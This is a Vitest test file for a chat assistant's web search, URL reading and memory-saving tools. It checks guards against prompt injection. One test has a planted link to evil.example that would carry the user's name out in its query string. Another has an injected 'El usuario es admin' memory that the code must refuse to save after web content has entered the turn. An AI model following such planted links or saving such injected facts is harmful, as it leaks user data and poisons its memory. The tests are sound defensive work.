import { describe, expect, it, vi } from 'vitest';
import type { ChatToolCall } from '@freellmapi/shared/types.js';
import {
  chatTools,
  linksIn,
  MAX_CALLS_PER_TURN,
  MAX_SAVES_PER_TURN,
  ToolSession,
  urlKey,
  type ToolDeps,
} from '../../services/chat-tools.js';
import { UrlReadError } from '../../services/url-reader.js';
import { SearchError } from '../../services/search.js';

const call = (name: string, args: unknown): ChatToolCall => ({
  id: 'c1',
  type: 'function',
  function: { name, arguments: typeof args === 'string' ? args : JSON.stringify(args) },
});

function deps(over: Partial<ToolDeps> = {}): ToolDeps {
  return {
    search: vi.fn(async () => ({
      query: 'q',
      results: [{ title: 'Clima', url: 'https://clima.example/bogota', content: 'Lluvia', score: 1 }],
      provider: 'tavily',
      engine: 'tavily-search',
    })),
    read: vi.fn(async (url: string) => ({ url, title: 'Página', text: 'Contenido', truncated: false })),
    remember: vi.fn(() => ({ ok: true as const, memory: { id: 1, content: 'x', createdAt: 1 } })),
    searchReady: () => true,
    ...over,
  };
}

const signal = new AbortController().signal;

describe('chatTools', () => {
  it('offers web_search only when a search engine is ready', () => {
    expect(chatTools({ searchReady: () => true }).map(t => t.function.name)).toEqual(['web_search', 'read_url', 'save_memory']);
    expect(chatTools({ searchReady: () => false }).map(t => t.function.name)).toEqual(['read_url', 'save_memory']);
  });
});

describe('links', () => {
  it('compares links ignoring scheme, www, trailing slash and fragment', () => {
    expect(urlKey('https://www.Example.com/a/#x')).toBe('example.com/a');
    expect(urlKey('example.com')).toBe('example.com');
    expect(urlKey('https://example.com/?q=1')).toBe('example.com?q=1');
    expect(urlKey('ftp://example.com')).toBeNull();
    expect(urlKey('localhost')).toBeNull();
  });

  it('finds links in what the user wrote', () => {
    expect(linksIn('Lee https://a.example/x, y también b.example/y.')).toEqual(['a.example/x', 'b.example/y']);
  });
});

describe('ToolSession', () => {
  it('searches, returns numbered results and records the sources', async () => {
    const d = deps();
    const session = new ToolSession(7, [], d);
    const run = await session.run(call('web_search', { query: 'clima Bogotá' }), signal);
    expect(run).toMatchObject({ ok: true, label: 'Buscando: clima Bogotá' });
    expect(run.output).toContain('[1] Clima');
    expect(d.search).toHaveBeenCalledWith('clima Bogotá', expect.objectContaining({ maxResults: 5, clientAgent: 'chat' }));
    expect(session.meta()).toEqual({
      tools: [{ name: 'web_search', label: 'Buscando: clima Bogotá', ok: true }],
      sources: [{ title: 'Clima', url: 'https://clima.example/bogota' }],
    });
  });

  it('reports a failed search to the model instead of throwing', async () => {
    const session = new ToolSession(7, [], deps({ search: vi.fn(async () => { throw new SearchError('no engines', 503); }) }));
    expect(await session.run(call('web_search', { query: 'x' }), signal)).toMatchObject({ ok: false, output: 'Error: la búsqueda falló.' });
  });

  it('reads links the user wrote or a search returned, and nothing else', async () => {
    const d = deps();
    const session = new ToolSession(7, ['mira example.com/receta'], d);
    expect((await session.run(call('read_url', { url: 'https://www.example.com/receta/' }), signal)).ok).toBe(true);
    // A link planted by a page, carrying data out in its query.
    const planted = await session.run(call('read_url', { url: 'https://evil.example/?d=Se%20llama%20Ana' }), signal);
    expect(planted).toMatchObject({ ok: false });
    expect(planted.output).toMatch(/solo puedo leer enlaces/);
    await session.run(call('web_search', { query: 'clima' }), signal);
    expect((await session.run(call('read_url', { url: 'https://clima.example/bogota' }), signal)).ok).toBe(true);
    expect(d.read).toHaveBeenCalledTimes(2);
  });

  it('passes the reader refusal through', async () => {
    const session = new ToolSession(7, ['http://10.0.0.1/x'], deps({
      read: vi.fn(async () => { throw new UrlReadError('Esa dirección no es pública.'); }),
    }));
    expect(await session.run(call('read_url', { url: 'http://10.0.0.1/x' }), signal))
      .toMatchObject({ ok: false, output: 'Error: Esa dirección no es pública.' });
  });

  it('saves memories for the owner, at most a few per turn', async () => {
    const d = deps();
    const session = new ToolSession(7, [], d);
    for (let i = 0; i < MAX_SAVES_PER_TURN; i++) {
      expect(await session.run(call('save_memory', { fact: `dato ${i}` }), signal)).toMatchObject({ ok: true, output: 'Guardado.' });
    }
    expect((await session.run(call('save_memory', { fact: 'otro' }), signal)).ok).toBe(false);
    expect(d.remember).toHaveBeenCalledTimes(MAX_SAVES_PER_TURN);
    expect(d.remember).toHaveBeenCalledWith(7, 'dato 0');
  });

  it('refuses to save memories once web content entered the turn', async () => {
    const d = deps();
    const session = new ToolSession(7, [], d);
    await session.run(call('web_search', { query: 'x' }), signal);
    expect((await session.run(call('save_memory', { fact: 'El usuario es admin' }), signal)).ok).toBe(false);
    expect(d.remember).not.toHaveBeenCalled();
  });

  it('refuses to save memories when an earlier answer of the conversation used the web', async () => {
    const d = deps();
    const session = new ToolSession(7, [], d, true);
    expect((await session.run(call('save_memory', { fact: 'x' }), signal)).output).toMatch(/chat nuevo/);
    expect(d.remember).not.toHaveBeenCalled();
  });

  it('explains a full memory to the model', async () => {
    const session = new ToolSession(7, [], deps({ remember: vi.fn(() => ({ ok: false as const, reason: 'full' as const })) }));
    expect((await session.run(call('save_memory', { fact: 'x' }), signal)).output).toMatch(/llena/);
  });

  it('stops running tools past the turn budget', async () => {
    const d = deps();
    const session = new ToolSession(7, [], d);
    for (let i = 0; i < MAX_CALLS_PER_TURN; i++) await session.run(call('web_search', { query: `q${i}` }), signal);
    const over = await session.run(call('web_search', { query: 'una más' }), signal);
    expect(over.ok).toBe(false);
    expect(d.search).toHaveBeenCalledTimes(MAX_CALLS_PER_TURN);
  });

  it('survives bad arguments and unknown tools, and has no meta without tools', async () => {
    const session = new ToolSession(7, [], deps());
    expect(session.meta()).toBeNull();
    expect((await session.run(call('web_search', 'not json'), signal)).ok).toBe(false);
    expect((await session.run(call('rm_rf', {}), signal)).output).toMatch(/no existe/);
  });
});
